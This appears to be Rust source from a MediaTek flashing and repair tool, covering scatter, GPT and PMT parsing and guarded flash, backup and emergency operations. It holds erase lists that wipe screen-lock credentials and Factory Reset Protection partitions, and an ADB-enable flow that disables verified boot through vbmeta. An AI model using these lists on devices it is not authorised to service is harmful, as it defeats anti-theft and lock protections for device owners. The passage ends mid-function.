use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::fs;
use std::io::{Read, Write};
use std::path::Path;
use std::time::Duration;

use crate::error::{BridgeError, Result};
use crate::mtk::{
    boot_stage_for, brom_handshake, detect_mtk as mtk_detect_mtk, find_bulk, is_mtk_vid,
    BromSession,
};
use crate::usb;
use crate::util::{
    ensure_dir, format_hex, format_hex_spaced, format_size, parse_hex, parse_size, read_file,
    write_file, ProgressReporter,
};

/// MTK scatter file entry (from SP Flash Tool scatter format)
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScatterEntry {
    pub partition_name: String,
    pub start_addr: u64,
    pub length: u64,
    pub filename: String,
    pub is_download: bool,
    pub partition_type: String,
    pub region: u32,
    pub storage_type: u32,
    pub reserved: bool,
    pub operation_type: String,
    pub backup_type: String,
    pub attributes: HashMap<String, String>,
}

impl ScatterEntry {
    pub fn size_mb(&self) -> f64 {
        self.length as f64 / (1024.0 * 1024.0)
    }

    pub fn is_valid(&self) -> bool {
        self.length > 0 && !self.filename.is_empty() && self.is_download
    }
}

/// Parsed scatter file
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScatterFile {
    pub entries: Vec<ScatterEntry>,
    pub version: String,
    pub platform: String,
    pub project: String,
    pub block_size: u32,
}

/// Parse a hex value from a scatter file (with optional 0x prefix). Errors
/// instead of silently defaulting to 0, so a typo in the scatter can never
/// turn into a flash at address/size 0.
fn parse_scatter_hex(val: &str) -> std::result::Result<u64, String> {
    let val = val.trim();
    let digits = val.trim_start_matches("0x").trim_start_matches("0X");
    if digits.is_empty() || !digits.chars().all(|c| c.is_ascii_hexdigit()) {
        return Err(format!("invalid hex value in scatter: '{val}'"));
    }
    u64::from_str_radix(digits, 16)
        .map_err(|e| format!("invalid hex value in scatter: '{val}' ({e})"))
}

impl ScatterFile {
    pub fn parse(path: &str) -> std::result::Result<Self, String> {
        let content = fs::read_to_string(path).map_err(|e| format!("read scatter: {e}"))?;
        let mut entries = Vec::new();
        let mut version = String::new();
        let mut platform = String::new();
        let mut project = String::new();
        let mut block_size = 512;

        // Simple SP Flash Tool scatter format parser
        for line in content.lines() {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            if line.starts_with("version:") {
                version = line.split(':').nth(1).unwrap_or("").trim().to_string();
            } else if line.starts_with("platform:") {
                platform = line.split(':').nth(1).unwrap_or("").trim().to_string();
            } else if line.starts_with("project:") {
                project = line.split(':').nth(1).unwrap_or("").trim().to_string();
            } else if line.starts_with("block_size:") {
                block_size = line
                    .split(':')
                    .nth(1)
                    .unwrap_or("512")
                    .trim()
                    .parse()
                    .unwrap_or(512);
            } else if line.starts_with("partition_name:") && line.len() > 15 {
                // New entry starts (SP Flash Tool scatter format: no leading dash)
                let mut entry = ScatterEntry {
                    partition_name: String::new(),
                    start_addr: 0,
                    length: 0,
                    filename: String::new(),
                    is_download: true,
                    partition_type: "normal".to_string(),
                    region: 0,
                    storage_type: 0,
                    reserved: false,
                    operation_type: "UPDATE".to_string(),
                    backup_type: "NONE".to_string(),
                    attributes: HashMap::new(),
                };
                // Parse the partition_name from this line
                if let Some(name) = line.split(':').nth(1) {
                    entry.partition_name = name.trim().to_string();
                }
                entries.push(entry);
            } else if let Some(last_entry) = entries.last_mut() {
                if line.starts_with("linear_start_addr:") || line.starts_with("start_addr:") {
                    let val = line.split(':').nth(1).unwrap_or("0").trim();
                    last_entry.start_addr = parse_scatter_hex(val).map_err(|e| e)?;
                } else if line.starts_with("partition_size:") || line.starts_with("length:") {
                    let val = line.split(':').nth(1).unwrap_or("0").trim();
                    last_entry.length = parse_scatter_hex(val).map_err(|e| e)?;
                } else if line.starts_with("file_name:") || line.starts_with("filename:") {
                    last_entry.filename = line.split(':').nth(1).unwrap_or("").trim().to_string();
                } else if line.starts_with("is_download:") {
                    last_entry.is_download =
                        line.split(':').nth(1).unwrap_or("true").trim() == "true";
                } else if line.starts_with("type:") {
                    last_entry.partition_type = line
                        .split(':')
                        .nth(1)
                        .unwrap_or("normal")
                        .trim()
                        .to_string();
                } else if line.starts_with("partition_type:") {
                    last_entry.partition_type = line
                        .split(':')
                        .nth(1)
                        .unwrap_or("normal")
                        .trim()
                        .to_string();
                } else if line.starts_with("region:") {
                    // Region is a string like EMMC_BOOT_1 or EMMC_USER
                    last_entry.region = match line.split(':').nth(1).unwrap_or("").trim() {
                        "EMMC_BOOT_1" => 1,
                        "EMMC_BOOT_2" => 2,
                        _ => 0,
                    };
                } else if line.starts_with("storage:") {
                    last_entry.storage_type = match line.split(':').nth(1).unwrap_or("").trim() {
                        "HW_STORAGE_EMMC" => 1,
                        _ => 0,
                    };
                } else if line.starts_with("storage_type:") {
                    last_entry.storage_type = line
                        .split(':')
                        .nth(1)
                        .unwrap_or("0")
                        .trim()
                        .parse()
                        .unwrap_or(0);
                } else if line.starts_with("is_reserved:") || line.starts_with("reserved:") {
                    last_entry.reserved =
                        line.split(':').nth(1).unwrap_or("false").trim() == "true";
                } else if line.starts_with("operation_type:") {
                    last_entry.operation_type = line
                        .split(':')
                        .nth(1)
                        .unwrap_or("UPDATE")
                        .trim()
                        .to_string();
                } else if line.starts_with("backup_type:") {
                    last_entry.backup_type =
                        line.split(':').nth(1).unwrap_or("NONE").trim().to_string();
                } else {
                    last_entry.attributes.insert(
                        line.split(':').next().unwrap_or("").trim().to_string(),
                        line.split(':').nth(1).unwrap_or("").trim().to_string(),
                    );
                }
            }
        }

        // Validate BEFORE filtering: a broken entry must be an error, not silently
        // dropped (silently dropping = the flash proceeds without that partition).
        for e in &entries {
            if e.length == 0 {
                return Err(format!(
                    "scatter entry '{}' has zero partition_size - refusing to flash",
                    e.partition_name
                ));
            }
            if e.filename.is_empty() {
                return Err(format!(
                    "scatter entry '{}' has no filename - refusing to flash",
                    e.partition_name
                ));
            }
            let f = &e.filename;
            let base = std::path::Path::new(f);
            if f.contains('/') || f.contains('\\') || f.contains("..") || base.is_absolute() {
                return Err(format!(
                    "unsafe filename in scatter for '{}': {:?} (must be a plain file name)",
                    e.partition_name, f
                ));
            }
        }

        // Filter to downloadable entries only
        entries.retain(|e| e.is_download && e.is_valid());

        Ok(ScatterFile {
            entries,
            version,
            platform,
            project,
            block_size,
        })
    }

    pub fn get_partition(&self, name: &str) -> Option<&ScatterEntry> {
        self.entries.iter().find(|e| e.partition_name == name)
    }

    pub fn print_summary(&self) {
        println!(
            "Scatter: {} v{} ({})",
            self.project, self.version, self.platform
        );
        println!("Block size: {} bytes", self.block_size);
        println!("Partitions ({}):", self.entries.len());
        for e in &self.entries {
            println!(
                "  {} - {}MB @ 0x{:X} [{}]",
                e.partition_name,
                e.size_mb(),
                e.start_addr,
                e.filename
            );
        }
    }
}

// ============================================================================
// PURE HELPERS (unit-tested without a device)
// ============================================================================

/// Raw LBA0 read window: covers the protective MBR, the GPT header and the
/// 128x128-byte entry array for BOTH 512- and 4096-byte logical sectors.
pub(crate) const GPT_RAW_WINDOW: u64 = 0x200000;

/// Sector sizes probed for the GPT header. Never assume 512: some eMMC/UFS
/// LUNs (and USB bridges) use 4096-byte sectors, where the header lives at
/// byte 4096 and every LBA must be scaled by 4096.
pub(crate) const GPT_SECTOR_SIZES: [usize; 2] = [512, 4096];

/// Start LBA of the MBR protective (0xEE) partition, if the first sector has
/// a valid MBR signature. Used ONLY to locate the GPT header.
fn mbr_protective_start_lba(data: &[u8]) -> Option<u64> {
    if data.len() < 512 || data[510] != 0x55 || data[511] != 0xAA {
        return None;
    }
    for i in 0..4 {
        let rec = 446 + i * 16;
        if data.get(rec + 4).copied() == Some(0xEE) {
            let bytes = data.get(rec + 8..rec + 12)?;
            return Some(u32::from_le_bytes(bytes.try_into().ok()?) as u64);
        }
    }
    None
}

/// Locate the GPT header in a raw image read from LBA0. Returns
/// `(header_offset, sector_size)`. Detection is by the `EFI PART` signature
/// at a 512- or 4096-byte boundary; the MBR is only consulted to find the
/// header when it is not at LBA1.
pub(crate) fn detect_gpt_header(data: &[u8]) -> Option<(usize, usize)> {
    for sector in GPT_SECTOR_SIZES {
        if data.get(sector..sector + 8) == Some(b"EFI PART".as_slice()) {
            return Some((sector, sector));
        }
    }
    let start_lba = mbr_protective_start_lba(data)?;
    for sector in GPT_SECTOR_SIZES {
        let off = (start_lba as usize).checked_mul(sector)?;
        if data.get(off..off + 8) == Some(b"EFI PART".as_slice()) {
            return Some((off, sector));
        }
    }
    None
}

fn parse_gpt_entry(entry: &[u8], sector: usize) -> Option<(String, u64, u64)> {
    if entry.len() < 128 || entry[0..16].iter().all(|&b| b == 0) {
        return None;
    }
    let start_lba = u64::from_le_bytes(entry[32..40].try_into().ok()?);
    let end_lba = u64::from_le_bytes(entry[40..48].try_into().ok()?);
    if end_lba < start_lba {
        return None;
    }
    let size = (end_lba - start_lba + 1).checked_mul(sector as u64)?;
    let start = start_lba.checked_mul(sector as u64)?;
    let name: String = entry[56..128]
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .take_while(|&c| c != 0)
        .map(|c| char::from_u32(c as u32).unwrap_or('\u{fffd}'))
        .collect();
    if name.is_empty() || size == 0 {
        return None;
    }
    Some((name, start, size))
}

/// Parse a GPT from a raw disk image read starting at LBA0 (protective MBR
/// included). Sector size is detected, not assumed. Returns
/// `(name, start_byte, size_bytes)`.
pub(crate) fn parse_gpt_disk_image(
    data: &[u8],
) -> std::result::Result<Vec<(String, u64, u64)>, String> {
    let (off, sector) = detect_gpt_header(data).ok_or_else(|| {
        "no GPT header (EFI PART) at a 512- or 4096-byte sector boundary, and no protective MBR pointing at one".to_string()
    })?;
    let hdr = data
        .get(off..off + 92)
        .ok_or_else(|| "GPT header truncated".to_string())?;
    let header_size = u32::from_le_bytes(hdr[12..16].try_into().unwrap()) as usize;
    if header_size < 92 || header_size > sector {
        return Err(format!("insane GPT header size {header_size}"));
    }
    let entry_lba = u64::from_le_bytes(hdr[72..80].try_into().unwrap());
    let num_entries = u32::from_le_bytes(hdr[80..84].try_into().unwrap()) as usize;
    let entry_size = u32::from_le_bytes(hdr[84..88].try_into().unwrap()) as usize;
    if num_entries == 0 || num_entries > 4096 {
        return Err(format!("insane GPT entry count {num_entries}"));
    }
    if !(128..=4096).contains(&entry_size) || entry_size & 7 != 0 {
        return Err(format!("insane GPT entry size {entry_size}"));
    }
    let entries_off = entry_lba
        .checked_mul(sector as u64)
        .and_then(|v| usize::try_from(v).ok())
        .ok_or_else(|| "GPT entry array offset overflows".to_string())?;
    let entries_end = num_entries
        .checked_mul(entry_size)
        .and_then(|len| entries_off.checked_add(len))
        .ok_or_else(|| "GPT entry array size overflows".to_string())?;
    if entries_end > data.len() {
        return Err(format!(
            "GPT entry array {entries_off}..{entries_end} lies outside the {}-byte read window",
            data.len()
        ));
    }
    let mut parts = Vec::new();
    for i in 0..num_entries {
        let start = entries_off + i * entry_size;
        if let Some((name, addr, size)) = parse_gpt_entry(&data[start..start + entry_size], sector)
        {
            parts.push((name, addr, size));
        }
    }
    Ok(parts)
}

/// Erase list for `mtk-screen-lock` (screen-lock credentials and their
/// backing stores). `frp` is deliberately absent: that is `mtk-frp-*`'s job.
pub(crate) fn screen_lock_partitions(wipe_userdata: bool) -> Vec<&'static str> {
    let mut parts = vec![
        "metadata",
        "persistent",
        "keystore",
        "oemkeystore",
        "protect1",
        "protect2",
        "misc",
    ];
    if wipe_userdata {
        // Factory-reset grade: also drops user data and cached state.
        parts.extend(["userdata", "cache", "nvdata"]);
    }
    parts
}

/// Vendor-reserve partitions: factory/identity data that a bulk erase must
/// never touch. Oppo/Realme keep device identity, Widevine/attestation and
/// sensor-calibration state in `opporeserve1/2/3` / `oplusreserve1/2/3`
/// (plus the small `oppo_custom` / `oplus_custom` slots); wiping them on a
/// working device is unrecoverable and is never needed for an FRP or lock
/// wipe. Distilled from the analysed Oppo/Realme scatter layouts (see
/// `operations/device_research/device_coverage.md` §4.3).
pub(crate) fn is_vendor_reserve_partition(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    n.starts_with("opporeserve")
        || n.starts_with("oplusreserve")
        || n == "oppo_custom"
        || n == "oplus_custom"
}

/// Erase list for `mtk-frp-*`: everything that holds the Factory Reset
/// Protection state plus the data stores behind a lock screen. Vendor-reserve
/// partitions are deliberately absent — they are factory data, not lock
/// state (see [`is_vendor_reserve_partition`]).
pub(crate) fn frp_lock_partitions() -> Vec<&'static str> {
    vec![
        "frp",
        "frp_a",
        "frp_b",
        "nvdata",
        "persistent",
        "metadata",
        "protect1",
        "protect2",
        "protect_s",
        "keystore",
        "oemkeystore",
    ]
}

/// Refuse FRP wipes unless the caller explicitly acknowledged the destructive operation.
fn require_frp_confirmation(i_understand: bool) -> Result<()> {
    if !i_understand {
        return Err(BridgeError::InvalidArgument(
            "refusing to erase FRP/lock partitions without --i-understand".to_string(),
        ));
    }
    Ok(())
}

/// Filter a device partition table for backup. Refuses an empty table and
/// skips zero-size entries (they cannot be dumped meaningfully).
pub(crate) fn plan_backup(parts: &[(String, u64, u64)]) -> Result<Vec<(String, u64, u64)>> {
    let plan: Vec<(String, u64, u64)> = parts
        .iter()
        .filter(|(_, _, size)| *size > 0)
        .cloned()
        .collect();
    if plan.is_empty() {
        return Err(BridgeError::InvalidArgument(
            "device partition table is empty (no dumpable partitions) — refusing to create an empty backup"
                .to_string(),
        ));
    }
    Ok(plan)
}

/// True when a scatter `region:` maps to the eMMC boot area
/// (`EMMC_BOOT_1` = 1 / `EMMC_BOOT_2` = 2; `EMMC_USER` = 0). Boot-area
/// images are only written when the caller opts in with
/// `--include-boot-regions`.
pub(crate) fn scatter_region_is_boot(region: u32) -> bool {
    matches!(region, 1 | 2)
}

/// Partition name the DA uses for an eMMC boot area. `None` for the user area.
pub(crate) fn boot_region_partition_name(region: u32) -> Option<&'static str> {
    match region {
        1 => Some("boot1"),
        2 => Some("boot2"),
        _ => None,
    }
}

/// Why an entry must not be flashed (None = flashable). Keeps the skip
/// decision pure so it can never silently write a boot-area image over a
/// user-area address.
pub(crate) fn flash_skip_reason(entry: &ScatterEntry) -> Option<String> {
    if scatter_region_is_boot(entry.region) {
        Some(
            "region EMMC_BOOT_1/EMMC_BOOT_2 (boot area) — pass --include-boot-regions to write it"
                .to_string(),
        )
    } else {
        None
    }
}

/// Options for the MTK firmware flasher.
#[derive(Debug, Clone, Default)]
pub struct FlashOptions {
    /// Write EMMC_BOOT_1/2 scatter entries to the DA's boot-area partitions.
    pub include_boot_regions: bool,
    /// "Format All + Download": erase each target before writing it.
    pub format_all: bool,
    /// With `format_all`, also erase userdata/cache.
    pub erase_userdata: bool,
    /// Preflight only: resolve, normalize and validate every image (existence,
    /// partition fit, boot-region rules) but write nothing to flash. The
    /// commercial-tool equivalent of a checksum/dry-run pass.
    pub dry_run: bool,
    /// When set, read the current content of every region that is about to be
    /// overwritten into this directory (`<partition>.preflash.img`) before
    /// writing it. Turns a wrong-folder flash into something restorable.
    pub backup_dir: Option<String>,
    /// Path to a JSON checkpoint recording which partitions have been
    /// successfully written. Used by `resume` to skip them on a re-run.
    pub checkpoint_path: Option<String>,
    /// Resume a previously interrupted flash: skip partitions whose checkpoint
    /// entry matches the current image hash, and persist progress as it goes.
    pub resume: bool,
    /// Skip the post-write read-back verification. Verification is ON by
    /// default (the commercial-tool behavior): every written region is read
    /// back and compared byte-for-byte with the source image, and a mismatch
    /// is a hard failure instead of a silent bad flash.
    pub no_verify: bool,
}

/// Options for the boot-image ADB enable flow (`mtk-adb-enable`).
#[derive(Debug, Clone)]
pub struct AdbEnableOptions {
    /// Prepare and validate the patched images but never write flash and
    /// never reboot.
    pub dry_run: bool,
    /// Skip the read-back verification of every written region. Verification
    /// is ON by default: a write that did not stick must never look like a
    /// successful ADB enable.
    pub no_verify: bool,
    /// Where the exact pre-write image is copied before flashing. Defaults to
    /// `out_dir` (the `.original.img` written by the prepare step).
    pub backup_dir: Option<String>,
    /// JSON checkpoint recording the partition hashes already written, so a
    /// re-run after an interruption resumes instead of reflashing them.
    pub checkpoint_path: Option<String>,
    /// Directory holding the dumped originals and the patched images.
    pub out_dir: String,
    /// Optional `prop.default` text used when the ramdisk's `default.prop`
    /// is a symlink into `/system`.
    pub prop_file: Option<String>,
    /// Also patch the vbmeta AVB flags (0x03: disable verification and
    /// hashtree), which a modified boot image needs on verified-boot devices.
    pub patch_vbmeta: bool,
    /// Reboot to normal mode after a successful run.
    pub reboot: bool,
}

impl Default for AdbEnableOptions {
    fn default() -> Self {
        Self {
            dry_run: false,
            no_verify: false,
            backup_dir: None,
            checkpoint_path: None,
            out_dir: "flashpilot-mtk-adb".to_string(),
            prop_file: None,
            patch_vbmeta: false,
            reboot: true,
        }
    }
}

/// Largest partition the emergency console will copy into memory as an undo
/// image. The copy is held in RAM so it can be written back even when the
/// partition is the one being erased; 512 MiB keeps that bounded, and anything
/// larger needs an explicit `--no-backup --i-understand` decision.
pub const EMERGENCY_BACKUP_CAP: u64 = 512 * 1024 * 1024;

/// Default directory for the emergency console's pre-write undo images.
pub(crate) const EMERGENCY_BACKUP_DIR: &str = "flashpilot-mtk-emergency";

/// Options for the MTK emergency console (`mtk-emergency-mode`).
///
/// There is no vendor "emergency" DA command; the console is a thin, verified
/// front-end over the existing DA primitives (GPT/F1/F2/F3), read-only unless
/// an explicit `--write`/`--erase` is paired with `--i-understand`.
#[derive(Debug, Clone, Default)]
pub struct EmergencyOptions {
    /// List the device partitions and stop (no operation).
    pub list: bool,
    /// Read one partition to a file: (partition, output file).
    pub read: Option<(String, String)>,
    /// Write one image to a partition: (partition, input file).
    pub write: Option<(String, String)>,
    /// Erase one partition.
    pub erase: Option<String>,
    /// Where the pre-write undo image goes (default `flashpilot-mtk-emergency`).
    pub backup_dir: Option<String>,
    /// Do not take an undo image. Only honoured together with `--i-understand`
    /// for writes, and required when the partition exceeds the in-memory cap.
    pub no_backup: bool,
    /// Skip the post-write read-back check. Verification is ON by default so a
    /// write that did not stick cannot look like a success.
    pub no_verify: bool,
    /// Report the planned operation without touching flash or rebooting.
    pub dry_run: bool,
    /// JSON checkpoint so a re-run after an interruption skips an image that is
    /// already on flash (same partition + same SHA-256).
    pub checkpoint_path: Option<String>,
    /// Explicit confirmation for write/erase: there is no undo for a
    /// wrong-victim write, so the destructive operations are opt-in.
    pub i_understand: bool,
    /// Reboot to normal mode after a successful, non-dry-run operation.
    pub reboot: bool,
}

/// Parse a `part=file` operand. Pure so the CLI/flag errors are unit-testable
/// and a malformed operand never reaches the DA (or a write path).
pub(crate) fn parse_part_op(
    spec: &str,
    flag: &str,
) -> std::result::Result<(String, String), String> {
    let Some((part, file)) = spec.split_once('=') else {
        return Err(format!(
            "{flag} expects part=file, got '{spec}' (missing '=')"
        ));
    };
    let part = part.trim();
    let file = file.trim();
    if part.is_empty() {
        return Err(format!(
            "{flag} expects part=file, got '{spec}' (empty partition)"
        ));
    }
    if file.is_empty() {
        return Err(format!(
            "{flag} expects part=file, got '{spec}' (empty file)"
        ));
    }
    Ok((part.to_string(), file.to_string()))
}

/// Exact GPT lookup by partition name. No fuzzy/A-B fallback: the emergency
/// console must operate on the partition the user named, and the caller's
/// error lists the available names instead of guessing a victim.
pub(crate) fn resolve_gpt_partition<'a>(
    parts: &'a [(String, u64, u64)],
    name: &str,
) -> Option<&'a (String, u64, u64)> {
    parts.iter().find(|(n, _, _)| n == name)
}

/// True when an undo image of `size` bytes may be held in memory.
pub(crate) fn emergency_backup_fits(size: u64) -> bool {
    size <= EMERGENCY_BACKUP_CAP
}

/// True when this run leaves flash untouched: listing, `--read` and every
/// `--dry-run` are read-only; only a real `--write`/`--erase` is not. Pure so
/// the report cannot claim `read_only: false` for a read or vice versa.
pub(crate) fn emergency_is_read_only(opts: &EmergencyOptions) -> bool {
    !((opts.write.is_some() || opts.erase.is_some()) && !opts.dry_run)
}

/// Reject contradictory/missing-confirmation options BEFORE any USB is opened,
/// so an unconfirmed write/erase can never touch the device.
pub(crate) fn validate_emergency_options(
    opts: &EmergencyOptions,
) -> std::result::Result<(), String> {
    let ops = usize::from(opts.read.is_some())
        + usize::from(opts.write.is_some())
        + usize::from(opts.erase.is_some());
    if ops > 1 {
        return Err("choose only one of --read/--write/--erase".to_string());
    }
    if opts.list && ops > 0 {
        return Err(
            "--list cannot be combined with --read/--write/--erase; drop --list".to_string(),
        );
    }
    if (opts.write.is_some() || opts.erase.is_some()) && !opts.i_understand {
        return Err(
            "refusing to write/erase without --i-understand (no undo for a wrong-victim \
                    write); re-run with --i-understand"
                .to_string(),
        );
    }
    Ok(())
}

/// A partition image that was patched on disk and is ready to be written by
/// the ADB enable flow.
struct PendingAdbPatch {
    partition: String,
    start: u64,
    /// Content read from the device before patching (the restore image).
    original: Vec<u8>,
    /// Where that restore image was saved.
    original_path: String,
    /// Patched image bytes to write.
    data: Vec<u8>,
    patched_path: String,
    summary: serde_json::Value,
}

/// Partition names a `--format-all` run erases before downloading: every
/// scatter target that resolves in the device GPT (A/B aware, user area
/// only), plus userdata/cache when asked. Pure so it is testable without a
/// device.
pub(crate) fn format_all_targets(
    entries: &[ScatterEntry],
    gpt: &[String],
    erase_userdata: bool,
) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for e in entries {
        if scatter_region_is_boot(e.region) {
            continue; // boot areas are firmware containers, not data
        }
        if is_vendor_reserve_partition(&e.partition_name) {
            continue; // factory/identity data: never a bulk-erase target
        }
        if let Some(name) = resolve_partition_name(&e.partition_name, gpt) {
            if !out.contains(&name) {
                out.push(name);
            }
        }
    }
    if erase_userdata {
        for extra in ["userdata", "cache"] {
            if gpt.iter().any(|g| g == extra) && !out.iter().any(|n| n == extra) {
                out.push(extra.to_string());
            }
        }
    }
    out
}

/// Resolve a scatter partition name against the device GPT: exact name
/// first, then the A/B slots `<name>_a` / `<name>_b`.
pub(crate) fn resolve_partition_name(name: &str, available: &[String]) -> Option<String> {
    if available.iter().any(|n| n == name) {
        return Some(name.to_string());
    }
    for suffix in ["_a", "_b"] {
        let candidate = format!("{name}{suffix}");
        if available.iter().any(|n| n == &candidate) {
            return Some(candidate);
        }
    }
    None
}

/// Refuse a write that does not fit inside the target partition.
///
/// `start` is the scatter's write address and `part_start`/`part_size` come
/// from the device GPT. Writing past the partition extent silently corrupts
/// the next partition (often `boot` or `nvdata`), which is exactly the kind of
/// damage that turns a flash into a brick. Commercial tools refuse the image
/// up front; so do we. `part_size == 0` means the GPT gave us nothing usable,
/// so the check is skipped rather than guessed.
pub(crate) fn check_write_fits(
    name: &str,
    start: u64,
    image_len: u64,
    part_start: u64,
    part_size: u64,
) -> std::result::Result<(), String> {
    if part_size == 0 {
        return Ok(());
    }
    let part_end = part_start.saturating_add(part_size);
    if start < part_start {
        return Err(format!(
            "{name}: write start 0x{start:x} is before the partition start 0x{part_start:x} \
             (refusing to write outside the partition)"
        ));
    }
    let end = match start.checked_add(image_len) {
        Some(end) => end,
        None => {
            return Err(format!(
                "{name}: image size {image_len} at 0x{start:x} overflows the address space"
            ))
        }
    };
    if end > part_end {
        return Err(format!(
            "{name}: image does not fit - 0x{start:x}..0x{end:x} ({} bytes) exceeds the \
             partition 0x{part_start:x}..0x{part_end:x} ({} bytes) by {} bytes",
            image_len,
            part_size,
            end - part_end
        ));
    }
    Ok(())
}

/// Parse an offset/length argument for the raw-region commands: `0x` hex,
/// plain decimal, or a human size such as `64MB`.
pub(crate) fn parse_offset_arg(arg: &str) -> Result<u64> {
    let trimmed = arg.trim();
    if let Some(hex) = trimmed
        .strip_prefix("0x")
        .or_else(|| trimmed.strip_prefix("0X"))
    {
        return u64::from_str_radix(hex, 16).map_err(|_| {
            BridgeError::InvalidArgument(format!("invalid hex offset: {arg:?}"))
        });
    }
    parse_size(trimmed)
}

/// Parser for the legacy MTK PMT (Partition Management Table) used by pre-GPT
/// chips. Format per mtkclient/Library/Partitions/pmt.py:
///   - magic "1vTP" (PMTv1) or "3vTP" (PMTv3)
///   - v1: 40 entries at offset 0x8, each 0x58 bytes:
///       name[64], size u64, part_id u64, offset u64, mask_flags u64
///       (reported offset adjusted by -0x88 to get the LBA)
///   - v3: entries stride 0x58 from offset 0x8 until a zero name
/// The table is usually found in a partition named "pmt". Returns an error
/// when no valid PMT is present; callers fall back to GPT parsing.
pub(crate) fn parse_pmt_table(data: &[u8]) -> std::result::Result<Vec<(String, u64, u64)>, String> {
    if data.len() < 0x10 {
        return Err("PMT data too short".to_string());
    }
    let magic = &data[0..4];
    if magic == b"1vTP" {
        let mut out = Vec::new();
        for i in 0..40 {
            let off = 0x8 + i * 0x58;
            if off + 0x58 > data.len() {
                break;
            }
            let entry = &data[off..off + 0x58];
            let name_end = entry[..64].iter().position(|&b| b == 0).unwrap_or(64);
            let name = String::from_utf8_lossy(&entry[..name_end]).to_string();
            if name.is_empty() {
                break;
            }
            if !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-') {
                break;
            }
            let size = u64::from_le_bytes(entry[64..72].try_into().unwrap());
            let offset = u64::from_le_bytes(entry[80..88].try_into().unwrap());
            if size == 0 {
                continue;
            }
            let lba = offset.saturating_sub(0x88);
            if name != "BMTPOOL" {
                out.push((name, lba, size));
            }
        }
        if out.is_empty() {
            return Err("PMTv1 had no usable entries".to_string());
        }
        return Ok(out);
    }
    if magic == b"3vTP" {
        let mut out = Vec::new();
        let mut pos = 0x8usize;
        while pos + 0x58 <= data.len() {
            let entry = &data[pos..pos + 0x58];
            let name_end = entry[..64].iter().position(|&b| b == 0).unwrap_or(64);
            let name = String::from_utf8_lossy(&entry[..name_end]).to_string();
            if name.is_empty() {
                break;
            }
            if !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-') {
                break;
            }
            let size = u64::from_le_bytes(entry[64..72].try_into().unwrap());
            let offset = u64::from_le_bytes(entry[72..80].try_into().unwrap());
            if size > 0 {
                out.push((name, offset, size));
            }
            pos += 0x58;
        }
        if out.is_empty() {
            return Err("PMTv3 had no usable entries".to_string());
        }
        return Ok(out);
    }
    Err(format!("unknown PMT magic: {:?}", magic))
}


/// Split an absolute byte range into the device partitions that cover it.
///
/// The DA's read/write commands take a partition name plus an absolute start
/// address, so an arbitrary offset range is expressible as one piece per
/// covering partition. Planning is done up front: a range that falls in a gap
/// or outside the GPT fails before anything is read or written, which is what
/// makes this safe enough to expose as an unbrick path.
pub(crate) fn plan_raw_region(
    parts: &[(String, u64, u64)],
    offset: u64,
    length: u64,
) -> std::result::Result<Vec<(String, u64, u64)>, String> {
    if length == 0 {
        return Err("raw region length is 0 (nothing to do)".to_string());
    }
    let end = offset
        .checked_add(length)
        .ok_or_else(|| format!("raw region 0x{offset:x}+{length} overflows the address space"))?;
    let mut cursor = offset;
    let mut out: Vec<(String, u64, u64)> = Vec::new();
    while cursor < end {
        let hit = parts.iter().find(|(_, start, size)| {
            *size > 0 && *start <= cursor && cursor < start.saturating_add(*size)
        });
        let Some((name, start, size)) = hit else {
            return Err(format!(
                "offset 0x{cursor:x} is not inside any GPT partition - refusing to touch \
                 unknown flash"
            ));
        };
        let piece_end = start.saturating_add(*size).min(end);
        out.push((name.clone(), cursor, piece_end - cursor));
        cursor = piece_end;
    }
    Ok(out)
}

/// Where a pre-flash backup of `name` goes. Path separators and `..` are
/// rejected so a hostile GPT name cannot escape the backup directory.
pub(crate) fn preflash_backup_path(
    dir: &std::path::Path,
    name: &str,
) -> std::result::Result<std::path::PathBuf, String> {
    if name.is_empty() || name.contains('/') || name.contains('\\') || name.contains("..") {
        return Err(format!("unsafe partition name for backup: {name:?}"));
    }
    Ok(dir.join(format!("{name}.preflash.img")))
}

/// Reject a backup file name that could escape the backup directory.
fn validate_backup_file_name(file: &str) -> std::result::Result<(), String> {
    if file.is_empty() || file.contains('/') || file.contains('\\') || file.contains("..") {
        return Err(format!("unsafe backup file name: {file:?}"));
    }
    Ok(())
}

/// Where a backup would go if nothing is overwritten: `<dir>/<file>`, or
/// `<dir>/<stem>-2.<ext>` when that name is taken. Undo images are never
/// clobbered — a second write/erase to the same partition must not destroy the
/// pristine copy the first one saved, which may be the only way back.
pub(crate) fn fresh_image_path(
    dir: &Path,
    file: &str,
) -> std::result::Result<std::path::PathBuf, String> {
    validate_backup_file_name(file)?;
    let base = dir.join(file);
    if !base.exists() {
        return Ok(base);
    }
    let (stem, ext) = match file.rsplit_once('.') {
        Some((stem, ext)) if !stem.is_empty() => (stem, Some(ext)),
        _ => (file, None),
    };
    for n in 2..=999u32 {
        let candidate = match ext {
            Some(ext) => dir.join(format!("{stem}-{n}.{ext}")),
            None => dir.join(format!("{stem}-{n}")),
        };
        if !candidate.exists() {
            return Ok(candidate);
        }
    }
    Err(format!(
        "too many existing backups named {file} in {}; move them out of the way",
        dir.display()
    ))
}

/// Save an undo image without ever overwriting an existing one. An identical
/// existing file is reused (a re-run does not pile up copies); a different one
/// is kept and the new image goes to the next free `-N` name, so the pristine
/// backup always survives. Returns the path actually holding `data`.
pub(crate) fn save_unique_image(
    dir: &Path,
    file: &str,
    data: &[u8],
) -> std::result::Result<String, String> {
    validate_backup_file_name(file)?;
    ensure_dir(dir).map_err(|e| format!("create backup dir {}: {e}", dir.display()))?;
    let base = dir.join(file);
    if base.is_file() {
        match fs::read(&base) {
            Ok(existing) if existing == data => {
                return Ok(base.to_string_lossy().into_owned());
            }
            Ok(_) => {}
            Err(e) => eprintln!("[mtk] warning: cannot read existing backup {base:?}: {e}"),
        }
    }
    let dest = fresh_image_path(dir, file)?;
    if dest != base {
        eprintln!(
            "[mtk] warning: {base:?} already holds a different image; keeping it and writing \
             {dest:?} instead (no backup is ever overwritten)"
        );
    }
    fs::write(&dest, data)
        .map_err(|e| format!("write backup {}: {e}", dest.display()))?;
